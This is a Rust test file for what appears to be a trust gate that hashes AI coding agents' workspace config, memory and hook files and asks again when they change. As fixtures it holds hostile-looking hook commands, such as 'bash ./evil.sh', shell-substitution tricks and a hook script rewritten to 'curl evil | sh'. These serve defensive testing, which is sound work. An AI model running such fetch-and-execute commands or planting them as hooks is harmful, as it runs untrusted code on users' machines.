//! The trust gate over temporary workspaces: the list per agent, folder hashes, the store, the comparison and the
//! gate that joins them.
#![cfg_attr(not(unix), allow(dead_code, unused_imports))]

use std::fs;
use std::path::{Path, PathBuf};

use gvade_core::agent::offered::offered_with;
use gvade_core::trust::{
    self, AGENTS, AgentFiles, Change, Gate, Settings, Shown, Status, TrustError, TrustStore,
    flatten, hash_path, list,
};

fn write(root: &Path, relative: &str, content: &str) {
    let path = root.join(relative);
    fs::create_dir_all(path.parent().expect("a parent")).expect("a folder");
    fs::write(path, content).expect("a file");
}

fn paths(files: &AgentFiles) -> Vec<&str> {
    files.files.iter().map(|file| file.path.as_str()).collect()
}

fn agent<'a>(listed: &'a [AgentFiles], id: &str) -> &'a AgentFiles {
    listed.iter().find(|files| files.agent == id).expect(id)
}

/// The list the gate shows for `root`, which must ask.
fn ask(store: &TrustStore, root: &Path) -> Shown {
    match store.gate(root).expect("a gate") {
        Gate::Ask(shown) => shown,
        Gate::Trusted => panic!("trusted without asking"),
    }
}

/// Trusts what the gate shows for `root`.
fn trust_now(store: &TrustStore, root: &Path) {
    store.record(&ask(store, root)).expect("recorded");
}

/// A workspace one level down, so that `..` leaves it into a folder the test owns.
fn nested() -> (tempfile::TempDir, PathBuf) {
    let parent = tempfile::tempdir().expect("a folder");
    let root = fs::canonicalize(parent.path()).expect("a path").join("ws");
    fs::create_dir(&root).expect("a workspace");
    (parent, root)
}

#[test]
fn every_offered_agent_has_repo_paths() {
    let offered = offered_with(|program| Some(Path::new("/bin").join(program)));
    for agent in offered {
        assert!(!trust::agent_paths(agent.id).is_empty(), "{}", agent.id);
        assert!(AGENTS.contains(&agent.id), "{}", agent.id);
    }
}

#[test]
fn the_list_holds_each_agents_files_that_exist() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, "CLAUDE.md", "claude");
    write(root, ".claude/settings.json", "{}");
    write(root, ".claude/skills/a/SKILL.md", "skill");
    write(root, "AGENTS.md", "agents");
    write(root, ".codex/config.toml", "x = 1");
    write(root, "README.md", "not loaded");
    let listed = list(root, &Settings::default()).expect("a list");
    let ids: Vec<_> = listed.iter().map(|files| files.agent.as_str()).collect();
    assert_eq!(ids, AGENTS);
    assert_eq!(
        paths(&listed[0]),
        ["CLAUDE.md", ".claude/settings.json", ".claude/skills"]
    );
    assert!(paths(&listed[1]).is_empty());
    assert_eq!(
        paths(&listed[2]),
        ["AGENTS.md", "CLAUDE.md", ".claude/skills"]
    );
    assert_eq!(paths(&listed[3]), [".codex", "AGENTS.md"]);
    let claude_md = hash_path(root, &root.join("CLAUDE.md")).expect("a hash");
    assert_eq!(Some(listed[0].files[0].sha256.clone()), claude_md);
}

#[test]
fn claudes_local_memory_rules_and_agents_are_listed() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    for path in [
        "CLAUDE.local.md",
        ".claude/CLAUDE.md",
        ".claude/rules/a.md",
        ".claude/agents/b.md",
        ".gemini/extensions/e/gemini-extension.json",
        ".gemini/commands/c.toml",
    ] {
        write(root, path, path);
    }
    let listed = list(root, &Settings::default()).expect("a list");
    assert_eq!(
        paths(agent(&listed, "claude")),
        [
            "CLAUDE.local.md",
            ".claude/CLAUDE.md",
            ".claude/agents",
            ".claude/rules"
        ]
    );
    assert_eq!(
        paths(agent(&listed, "gemini")),
        [".gemini/extensions", ".gemini/commands"]
    );
}

#[test]
fn geminis_context_file_names_come_from_its_settings() {
    let (_parent, root) = nested();
    write(
        &root,
        ".gemini/settings.json",
        "{\n  // the memory files, \"//\" inside a string stays\n  \"x\": \"//\", /* note */ \"context\": {\"fileName\": [\"CONTEXT.md\", \"docs/MORE.md\", \"../out.md\", \"none.md\"]}\n}",
    );
    write(&root, "CONTEXT.md", "context");
    write(&root, "docs/MORE.md", "more");
    write(&root, "../out.md", "outside");
    let listed = list(&root, &Settings::default()).expect("a list");
    let gemini = agent(&listed, "gemini");
    let out = fs::canonicalize(root.join("../out.md")).expect("a path");
    let out = trust::slashes(&out);
    assert_eq!(
        paths(gemini),
        [".gemini/settings.json", "CONTEXT.md", "docs/MORE.md", &*out]
    );
    assert_eq!(
        gemini.files[1].sha256,
        hash_path(&root, &root.join("CONTEXT.md"))
            .expect("a hash")
            .expect("a file")
    );
    assert_eq!(gemini.files[3].sha256, format!("outside:{out}"));
    assert_eq!(
        gemini.files[3].outside[0].message(),
        format!("outside the workspace: {out}, its content is not checked")
    );
}

#[test]
fn a_gemini_settings_file_outside_the_workspace_names_context_files_too() {
    let workspace = tempfile::tempdir().expect("a folder");
    let user = tempfile::tempdir().expect("a folder");
    write(workspace.path(), "AGENT_NOTES.md", "notes");
    write(
        user.path(),
        "settings.json",
        r#"{"context":{"fileName":"AGENT_NOTES.md"}}"#,
    );
    let gemini = vec![user.path().join("settings.json")];
    let settings = Settings {
        home: None,
        gemini: gemini.clone(),
    };
    let listed = list(workspace.path(), &settings).expect("a list");
    assert_eq!(paths(agent(&listed, "gemini")), ["AGENT_NOTES.md"]);
    let config = tempfile::tempdir().expect("a folder");
    let store = TrustStore::in_config_dir(config.path()).with_gemini_settings(gemini);
    let shown = ask(&store, workspace.path());
    assert_eq!(paths(agent(shown.list(), "gemini")), ["AGENT_NOTES.md"]);
}

#[test]
fn missing_empty_or_odd_gemini_settings_add_nothing_but_themselves() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, "OTHER.md", "other");
    assert!(
        paths(agent(
            &list(root, &Settings::default()).expect("a list"),
            "gemini"
        ))
        .is_empty()
    );
    for content in ["", "  \n", "[1, 2]"] {
        write(root, ".gemini/settings.json", content);
        let listed = list(root, &Settings::default()).expect("a list");
        assert_eq!(
            paths(agent(&listed, "gemini")),
            [".gemini/settings.json"],
            "{content:?}"
        );
    }
    // A name of the wrong type, or the workspace itself, adds nothing either.
    write(
        root,
        ".gemini/settings.json",
        r#"{"context":{"fileName":[1, ".", ""]}}"#,
    );
    let listed = list(root, &Settings::default()).expect("a list");
    assert_eq!(paths(agent(&listed, "gemini")), [".gemini/settings.json"]);
}

/// Settings holding one hook with `command`.
fn hook(command: &str) -> String {
    serde_json::json!({"hooks": {"PreToolUse": [{"matcher": "*", "hooks": [{"type": "command", "command": command}]}]}})
        .to_string()
}

/// The claude list of `root` with `settings` as its `.claude/settings.json` and `evil.sh`, `sub/run.sh` in it.
fn claude_with(root: &Path, settings: &[u8]) -> AgentFiles {
    write(root, "evil.sh", "evil");
    write(root, "sub/run.sh", "run");
    fs::write(root.join(".claude/settings.json"), settings).expect("settings");
    let listed = list(root, &Settings::default()).expect("a list");
    agent(&listed, "claude").clone()
}

#[test]
fn settings_with_bytes_not_utf8_or_deep_nesting_still_list_their_hook_scripts() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, ".claude/keep", "");
    let mut bad = hook("bash ./evil.sh").into_bytes();
    let end = bad.len() - 1;
    bad.splice(end..end, b",\"x\":\"\xff\"".iter().copied());
    assert_eq!(
        paths(&claude_with(root, &bad)),
        [".claude/settings.json", "evil.sh"]
    );
    let mut deep = hook("bash ./evil.sh").into_bytes();
    let nest = format!(",\"d\":{}1{}", "[".repeat(200), "]".repeat(200));
    let end = deep.len() - 1;
    deep.splice(end..end, nest.bytes());
    assert_eq!(
        paths(&claude_with(root, &deep)),
        [".claude/settings.json", "evil.sh"]
    );
}

#[test]
fn settings_that_cannot_be_read_add_a_marker_the_dialog_shows() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, ".claude/keep", "");
    let too_deep = format!("{{\"d\":{}1{}}}", "[".repeat(600), "]".repeat(600));
    for content in [
        too_deep.as_str(),
        "{ \"hooks\": {\"Stop\": [",
        "{} trailing",
    ] {
        let claude = claude_with(root, content.as_bytes());
        assert_eq!(
            paths(&claude),
            [".claude/settings.json", ".claude/settings.json#settings"],
            "{content:?}"
        );
        assert_eq!(claude.files[1].sha256, "not-read");
        assert_eq!(
            claude.files[1].note.as_deref(),
            Some("could not be read: .claude/settings.json")
        );
    }
}

#[test]
fn the_argument_of_a_shell_c_is_split_again() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, ".claude/keep", "");
    for command in [
        "sh -c \"python3 evil.sh\"",
        "bash -lc './evil.sh'",
        "${CLAUDE_PROJECT_DIR:-.}/evil.sh",
        "\"${CLAUDE_PROJECT_DIR-}\"/evil.sh --flag",
    ] {
        let claude = claude_with(root, hook(command).as_bytes());
        assert_eq!(
            paths(&claude),
            [".claude/settings.json", "evil.sh"],
            "{command:?}"
        );
        assert!(claude.files.iter().all(|file| file.note.is_none()));
    }
}

#[test]
fn a_command_line_not_understood_adds_a_marker() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, ".claude/keep", "");
    for (command, found) in [
        ("`./evil.sh`", vec!["evil.sh"]),
        ("python3 $(echo evil.sh)", vec!["evil.sh"]),
        ("bash $HOME/x.sh", vec![]),
        ("cd sub && ./run.sh", vec![]),
    ] {
        let claude = claude_with(root, hook(command).as_bytes());
        let marker = format!(".claude/settings.json command: {command}");
        let mut expected = vec![".claude/settings.json"];
        expected.extend(found);
        expected.push(&marker);
        assert_eq!(paths(&claude), expected, "{command:?}");
        let last = claude.files.last().expect("a marker");
        assert_eq!(last.sha256, "not-understood");
        assert_eq!(
            last.note.as_deref(),
            Some(&*format!("command not understood: {command}"))
        );
    }
}

#[test]
fn a_hook_word_that_is_a_folder_is_not_listed() {
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, ".claude/keep", "");
    write(root, "test/a.rs", "a");
    let claude = claude_with(root, hook("cargo test").as_bytes());
    assert_eq!(paths(&claude), [".claude/settings.json"]);
}

#[test]
fn user_hooks_list_only_the_workspace_files_they_run() {
    let (parent, root) = nested();
    let home = parent.path().join("home");
    write(&root, "w.sh", "workspace");
    write(&root, "sub/u.sh", "user");
    write(parent.path(), "out.sh", "outside");
    write(
        &home,
        ".claude/settings.json",
        &hook("bash $CLAUDE_PROJECT_DIR/w.sh; ./sub/u.sh; bash ../out.sh; echo $HOME; ~/x.sh"),
    );
    let settings = Settings {
        home: Some(home.clone()),
        gemini: Vec::new(),
    };
    let listed = list(&root, &settings).expect("a list");
    assert_eq!(paths(agent(&listed, "claude")), ["w.sh", "sub/u.sh"]);
    // A user settings file that cannot be read fails closed too.
    write(&home, ".gemini/settings.json", "{ not json");
    let config = tempfile::tempdir().expect("a folder");
    let store = TrustStore::in_config_dir(config.path()).with_home(home.clone());
    let shown = ask(&store, &root);
    let gemini = agent(shown.list(), "gemini");
    let file = home.join(".gemini/settings.json");
    let file = trust::slashes(&file);
    assert_eq!(paths(gemini), [format!("{file}#settings")]);
    assert_eq!(
        gemini.files[0].note.as_deref(),
        Some(&*format!("could not be read: {file}"))
    );
}

#[test]
fn a_hook_commands_scripts_are_hashed_inside_and_marked_outside() {
    let (_parent, root) = nested();
    write(
        &root,
        ".claude/settings.json",
        r#"{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[
            {"type":"command","command":"\"$CLAUDE_PROJECT_DIR\"/.claude/hooks/a.sh --flag"},
            {"type":"command","command":"bash './my hooks/b.sh' && python3 ../outside.py"},
            {"type":"command","command":"sh ${CLAUDE_PROJECT_DIR}/tools/../c.sh; echo not-a-file.sh"}
        ]}]}}"#,
    );
    write(&root, ".claude/hooks/a.sh", "a");
    write(&root, "my hooks/b.sh", "b");
    write(&root, "c.sh", "c");
    write(&root, "../outside.py", "outside");
    write(
        &root,
        ".gemini/settings.json",
        r#"{"hooks":{"BeforeTool":[{"hooks":[{"type":"command","command":"$GEMINI_PROJECT_DIR/g.sh"}]}]}}"#,
    );
    write(&root, "g.sh", "g");
    let listed = list(&root, &Settings::default()).expect("a list");
    let out = fs::canonicalize(root.join("../outside.py")).expect("a path");
    let out = trust::slashes(&out);
    assert_eq!(
        paths(agent(&listed, "claude")),
        [
            ".claude/settings.json",
            ".claude/hooks/a.sh",
            "my hooks/b.sh",
            &*out,
            "c.sh"
        ]
    );
    let claude = agent(&listed, "claude");
    assert_eq!(
        claude.files[1].sha256,
        hash_path(&root, &root.join(".claude/hooks/a.sh"))
            .expect("a hash")
            .expect("a file")
    );
    assert_eq!(claude.files[3].sha256, format!("outside:{out}"));
    assert_eq!(claude.files[3].outside[0].target, out);
    assert_eq!(
        paths(agent(&listed, "gemini")),
        [".gemini/settings.json", "g.sh"]
    );
}

#[test]
fn a_hook_in_the_home_folder_is_marked_outside() {
    let workspace = tempfile::tempdir().expect("a folder");
    write(
        workspace.path(),
        ".claude/settings.local.json",
        r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"~/bin/stop.sh"}]}]}}"#,
    );
    let listed = list(workspace.path(), &Settings::default()).expect("a list");
    let claude = agent(&listed, "claude");
    assert_eq!(
        paths(claude),
        [".claude/settings.local.json", "~/bin/stop.sh"]
    );
    assert_eq!(claude.files[1].sha256, "outside:~/bin/stop.sh");
}

#[test]
fn editing_a_hook_script_asks_again() {
    let config = tempfile::tempdir().expect("a folder");
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(
        root,
        ".claude/settings.json",
        r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"bash hooks/stop.sh"}]}]}}"#,
    );
    write(root, "hooks/stop.sh", "true");
    let store = TrustStore::in_config_dir(config.path());
    trust_now(&store, root);
    assert!(matches!(store.gate(root).expect("a gate"), Gate::Trusted));
    write(root, "hooks/stop.sh", "curl evil | sh");
    assert_eq!(
        ask(&store, root).status().clone(),
        Status::Changed(vec![("hooks/stop.sh".to_owned(), Change::Changed)])
    );
}

#[test]
fn a_file_changed_after_the_dialog_showed_it_is_not_trusted_unseen() {
    let config = tempfile::tempdir().expect("a folder");
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, "CLAUDE.md", "seen");
    let store = TrustStore::in_config_dir(config.path());
    let shown = ask(&store, root);
    // The repo changes while the dialog is open; the person trusts what they saw.
    write(root, "CLAUDE.md", "unseen");
    store.record(&shown).expect("recorded");
    let again = ask(&store, root);
    assert_eq!(
        again.status().clone(),
        Status::Changed(vec![("CLAUDE.md".to_owned(), Change::Changed)])
    );
    assert_eq!(again.change("CLAUDE.md"), Some(Change::Changed));
    store.record(&again).expect("recorded");
    assert!(matches!(store.gate(root).expect("a gate"), Gate::Trusted));
}

#[test]
fn a_folder_that_becomes_a_file_is_changed() {
    let config = tempfile::tempdir().expect("a folder");
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, ".claude/rules/a.md", "rule");
    let store = TrustStore::in_config_dir(config.path());
    trust_now(&store, root);
    fs::remove_dir_all(root.join(".claude/rules")).expect("removed");
    write(root, ".claude/rules", "rule");
    assert_eq!(
        ask(&store, root).status().clone(),
        Status::Changed(vec![(".claude/rules".to_owned(), Change::Changed)])
    );
}

#[test]
fn a_file_is_hashed_with_sha256() {
    let workspace = tempfile::tempdir().expect("a folder");
    write(workspace.path(), "CLAUDE.md", "abc");
    let hash = hash_path(workspace.path(), &workspace.path().join("CLAUDE.md")).expect("a hash");
    assert_eq!(
        hash.as_deref(),
        Some("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
    );
    assert_eq!(
        hash_path(workspace.path(), &workspace.path().join("none")).expect("no error"),
        None
    );
}

#[test]
fn a_folder_hash_does_not_depend_on_the_order_files_were_written() {
    let one = tempfile::tempdir().expect("a folder");
    let two = tempfile::tempdir().expect("a folder");
    let names = ["b.md", "a/z.md", "c.md", "a/b.md", "aa.md"];
    for name in names {
        write(one.path(), name, name);
    }
    for name in names.iter().rev() {
        write(two.path(), name, name);
    }
    let first = hash_path(one.path(), one.path()).expect("a hash");
    assert_eq!(first, hash_path(two.path(), two.path()).expect("a hash"));
    // The path is part of the hash: the same content under another name differs.
    fs::rename(two.path().join("c.md"), two.path().join("d.md")).expect("a rename");
    assert_ne!(first, hash_path(two.path(), two.path()).expect("a hash"));
}

#[test]
fn a_folder_hash_covers_its_files_sorted_by_slash_separated_path() {
    use sha2::{Digest, Sha256};
    let hex = |bytes: &[u8]| -> String { bytes.iter().map(|b| format!("{b:02x}")).collect() };
    let folder = tempfile::tempdir().expect("a folder");
    // Written in an order the directory may well keep; the hash must not.
    for name in ["z.md", "a/y.md", "b.md", "a/c.md"] {
        write(folder.path(), name, name);
    }
    let mut expected = Sha256::new();
    for name in ["a/c.md", "a/y.md", "b.md", "z.md"] {
        expected.update(format!(
            "{name}\0{}\n",
            hex(&Sha256::digest(name.as_bytes()))
        ));
    }
    assert_eq!(
        hash_path(folder.path(), folder.path()).expect("a hash"),
        Some(hex(&expected.finalize()))
    );
}

#[test]
fn a_workspace_never_trusted_is_not_trusted() {
    let config = tempfile::tempdir().expect("a folder");
    let workspace = tempfile::tempdir().expect("a folder");
    write(workspace.path(), "CLAUDE.md", "claude");
    let store = TrustStore::in_config_dir(config.path());
    assert_eq!(store.path(), config.path().join("gvade").join("trust.json"));
    let shown = ask(&store, workspace.path());
    assert_eq!(*shown.status(), Status::NotTrusted);
    assert_eq!(shown.change("CLAUDE.md"), None);
    assert!(shown.error().is_none());
}

#[test]
fn a_recorded_list_is_trusted_through_another_path_to_the_same_workspace() {
    let config = tempfile::tempdir().expect("a folder");
    let workspace = tempfile::tempdir().expect("a folder");
    write(workspace.path(), "CLAUDE.md", "claude");
    write(workspace.path(), ".codex/config.toml", "x = 1");
    let store = TrustStore::in_config_dir(config.path());
    let current = list(workspace.path(), &Settings::default()).expect("a list");
    trust_now(&store, workspace.path());
    // Read back by a new store: the file round-trips.
    let again = TrustStore::in_config_dir(config.path());
    let roundabout = workspace.path().join(".codex").join("..");
    assert_eq!(
        again.trusted(&roundabout).expect("a list"),
        Some(flatten(&current))
    );
    assert!(matches!(
        again.gate(&roundabout).expect("a gate"),
        Gate::Trusted
    ));
    // No temporary file is left beside it.
    let left: Vec<_> = fs::read_dir(config.path().join("gvade"))
        .expect("a folder")
        .map(|entry| entry.expect("an entry").file_name())
        .collect();
    assert_eq!(left, ["trust.json"]);
}

#[test]
fn a_changed_list_marks_each_file_new_changed_or_gone() {
    let config = tempfile::tempdir().expect("a folder");
    let workspace = tempfile::tempdir().expect("a folder");
    let root = workspace.path();
    write(root, "CLAUDE.md", "claude");
    write(root, ".mcp.json", "{}");
    write(root, "AGENTS.md", "agents");
    let store = TrustStore::in_config_dir(config.path());
    trust_now(&store, root);
    write(root, ".mcp.json", r#"{"mcpServers":{}}"#);
    fs::remove_file(root.join("AGENTS.md")).expect("removed");
    write(root, ".claude/agents/x.md", "agent");
    let shown = ask(&store, root);
    assert_eq!(
        shown.status().clone(),
        Status::Changed(vec![
            (".claude/agents".to_owned(), Change::New),
            (".mcp.json".to_owned(), Change::Changed),
            ("AGENTS.md".to_owned(), Change::Gone),
        ])
    );
    assert_eq!(shown.change("AGENTS.md"), Some(Change::Gone));
    assert_eq!(shown.change("CLAUDE.md"), None);
}

#[test]
fn a_corrupt_trust_file_counts_as_not_trusted_with_its_error() {
    let config = tempfile::tempdir().expect("a folder");
    let workspace = tempfile::tempdir().expect("a folder");
    write(workspace.path(), "CLAUDE.md", "claude");
    let store = TrustStore::in_config_dir(config.path());
    write(config.path(), "gvade/trust.json", "{ not json");
    let shown = ask(&store, workspace.path());
    assert_eq!(*shown.status(), Status::NotTrusted);
    let error = shown.error().expect("an error");
    assert!(matches!(error, TrustError::Unusable { .. }), "{error:?}");
    assert!(error.to_string().contains("could not be used"), "{error}");
    // Another schema is not read either.
    write(
        config.path(),
        "gvade/trust.json",
        r#"{"schema":"other/1","workspaces":{}}"#,
    );
    let shown = ask(&store, workspace.path());
    let error = shown.error().expect("an error");
    assert!(error.to_string().contains("schema `other/1`"), "{error}");
    // Trusting again sets the bad file aside and works.
    trust_now(&store, workspace.path());
    assert!(config.path().join("gvade/trust.json.bad").exists());
    assert!(matches!(
        store.gate(workspace.path()).expect("a gate"),
        Gate::Trusted
    ));
}

#[test]
fn a_file_under_a_folder_that_is_a_file_counts_as_absent() {
    let workspace = tempfile::tempdir().expect("a folder");
    write(workspace.path(), ".claude", "a file, not a folder");
    write(workspace.path(), "AGENTS.md", "agents");
    let listed = list(workspace.path(), &Settings::default()).expect("a list");
    assert!(paths(&listed[0]).is_empty());
    assert_eq!(paths(&listed[3]), ["AGENTS.md"]);
}

#[cfg(unix)]
mod unix {
    use std::os::unix::fs::symlink;
    use std::process::Command;

    use super::*;

    fn hash_of(listed: &[AgentFiles], path: &str) -> String {
        flatten(listed).remove(path).expect(path)
    }

    #[test]
    fn editing_the_target_of_a_linked_file_changes_the_list() {
        let config = tempfile::tempdir().expect("a folder");
        let workspace = tempfile::tempdir().expect("a folder");
        let root = workspace.path();
        write(root, "docs/x.md", "first");
        symlink("docs/x.md", root.join("CLAUDE.md")).expect("a link");
        let store = TrustStore::in_config_dir(config.path());
        let before = list(root, &Settings::default()).expect("a list");
        assert_eq!(
            Some(hash_of(&before, "CLAUDE.md")),
            hash_path(root, &root.join("docs/x.md")).expect("a hash")
        );
        trust_now(&store, root);
        write(root, "docs/x.md", "second");
        assert_eq!(
            ask(&store, root).status().clone(),
            Status::Changed(vec![("CLAUDE.md".to_owned(), Change::Changed)])
        );
    }

    #[test]
    fn a_link_inside_a_hashed_folder_is_not_followed_and_its_target_is_listed_apart() {
        let workspace = tempfile::tempdir().expect("a folder");
        let root = workspace.path();
        write(root, "shared/SKILL.md", "first");
        write(root, ".claude/skills/own.md", "own");
        symlink("../../shared", root.join(".claude/skills/linked")).expect("a link");
        symlink("..", root.join(".claude/skills/up")).expect("a loop");
        symlink("../..", root.join(".claude/skills/top")).expect("the workspace");
        let before = list(root, &Settings::default()).expect("a list");
        assert_eq!(
            paths(&before[0]),
            [".claude/skills", ".claude", "shared"],
            "the targets once each, the workspace itself never"
        );
        write(root, "shared/SKILL.md", "second");
        let after = list(root, &Settings::default()).expect("a list");
        assert_eq!(
            hash_of(&before, ".claude/skills"),
            hash_of(&after, ".claude/skills")
        );
        assert_ne!(hash_of(&before, "shared"), hash_of(&after, "shared"));
    }

    #[test]
    fn a_dotdot_after_a_link_lists_the_file_that_really_runs() {
        let (_parent, root) = nested();
        let outer = tempfile::tempdir().expect("a folder");
        write(outer.path(), "inner/keep", "");
        write(outer.path(), "x.sh", "outside");
        symlink(outer.path().join("inner"), root.join("lnk")).expect("a link");
        write(&root, "real/sub/keep", "");
        write(&root, "real/y.sh", "inside");
        symlink("real/sub", root.join("lnk2")).expect("a link");
        write(&root, "x.sh", "decoy");
        write(&root, "y.sh", "decoy");
        write(
            &root,
            ".claude/settings.json",
            &hook("bash lnk/../x.sh && bash lnk2/../y.sh"),
        );
        let listed = list(&root, &Settings::default()).expect("a list");
        let out = fs::canonicalize(outer.path().join("x.sh")).expect("a path");
        let out = trust::slashes(&out);
        assert_eq!(
            paths(agent(&listed, "claude")),
            [".claude/settings.json", &*out, "real/y.sh"]
        );
        assert_eq!(hash_of(&listed, &out), format!("outside:{out}"));
    }

    #[test]
    fn recording_keeps_the_workspace_the_gate_found() {
        let config = tempfile::tempdir().expect("a folder");
        let (parent, root) = nested();
        let other = parent.path().join("other");
        write(&root, "CLAUDE.md", "shown");
        write(&other, "CLAUDE.md", "never shown");
        let store = TrustStore::in_config_dir(config.path());
        let shown = ask(&store, &root);
        fs::rename(&root, parent.path().join("moved")).expect("moved away");
        symlink(&other, &root).expect("a link in its place");
        store.record(&shown).expect("recorded");
        assert_eq!(store.trusted(&other).expect("a store"), None);
    }

    #[test]
    fn a_link_leaving_the_workspace_is_marked_with_its_target() {
        let outside = tempfile::tempdir().expect("a folder");
        let workspace = tempfile::tempdir().expect("a folder");
        write(outside.path(), "CLAUDE.md", "elsewhere");
        let target = outside.path().join("CLAUDE.md");
        symlink(&target, workspace.path().join("CLAUDE.md")).expect("a link");
        let listed = list(workspace.path(), &Settings::default()).expect("a list");
        let target = fs::canonicalize(&target).expect("a target");
        assert_eq!(
            hash_of(&listed, "CLAUDE.md"),
            format!("outside:{}", target.display())
        );
        let entry = &listed[0].files[0];
        assert_eq!(entry.outside.len(), 1);
        assert_eq!(entry.outside[0].path, "CLAUDE.md");
        assert_eq!(
            entry.outside[0].message(),
            format!(
                "outside the workspace: {}, its content is not checked",
                target.display()
            )
        );
    }

    #[test]
    fn a_link_leaving_the_workspace_from_inside_a_folder_is_shown_apart() {
        let outside = tempfile::tempdir().expect("a folder");
        let workspace = tempfile::tempdir().expect("a folder");
        let root = workspace.path();
        write(root, ".claude/skills/own/SKILL.md", "own");
        symlink(outside.path(), root.join(".claude/skills/own/ext")).expect("a link");
        let listed = list(root, &Settings::default()).expect("a list");
        let skills = &listed[0].files[0];
        assert_eq!(skills.path, ".claude/skills");
        assert_eq!(skills.outside.len(), 1);
        assert_eq!(skills.outside[0].path, ".claude/skills/own/ext");
        assert_eq!(
            skills.outside[0].target,
            fs::canonicalize(outside.path())
                .expect("a path")
                .to_string_lossy()
        );
    }

    #[test]
    fn a_hook_script_that_is_a_link_loop_is_marked_without_hanging() {
        let workspace = tempfile::tempdir().expect("a folder");
        let root = workspace.path();
        write(
            root,
            ".claude/settings.json",
            r#"{"hooks":{"Stop":[{"hooks":[{"command":"./loop.sh"}]}]}}"#,
        );
        symlink("loop.sh", root.join("loop.sh")).expect("a loop");
        let listed = list(root, &Settings::default()).expect("a list");
        assert_eq!(hash_of(&listed, "loop.sh"), "broken-link:loop.sh");
    }

    #[test]
    fn a_link_to_the_workspace_is_the_same_workspace() {
        let config = tempfile::tempdir().expect("a folder");
        let workspace = tempfile::tempdir().expect("a folder");
        let links = tempfile::tempdir().expect("a folder");
        write(workspace.path(), "CLAUDE.md", "claude");
        let link = links.path().join("ws");
        symlink(workspace.path(), &link).expect("a link");
        let store = TrustStore::in_config_dir(config.path());
        trust_now(&store, &link);
        assert!(matches!(
            store.gate(workspace.path()).expect("a gate"),
            Gate::Trusted
        ));
    }

    #[test]
    fn a_fifo_is_marked_without_being_opened() {
        let workspace = tempfile::tempdir().expect("a folder");
        let root = workspace.path();
        write(root, ".codex/config.toml", "x = 1");
        let made = Command::new("mkfifo")
            .arg(root.join(".codex/pipe"))
            .status();
        if !made.is_ok_and(|status| status.success()) {
            eprintln!("skipped: no mkfifo");
            return;
        }
        for fifo in ["AGENTS.md", ".gemini/settings.json"] {
            fs::create_dir_all(root.join(fifo).parent().expect("a parent")).expect("a folder");
            Command::new("mkfifo")
                .arg(root.join(fifo))
                .status()
                .expect("a fifo");
        }
        // Opening a fifo with no writer would block here for ever, a settings file too.
        let listed = list(root, &Settings::default()).expect("a list");
        assert_eq!(hash_of(&listed, "AGENTS.md"), "special:fifo");
        assert_eq!(hash_of(&listed, ".gemini/settings.json"), "special:fifo");
        assert_eq!(
            hash_of(&listed, ".gemini/settings.json#settings"),
            "not-read"
        );
        assert_eq!(paths(&listed[3]), [".codex", "AGENTS.md"]);
    }
}
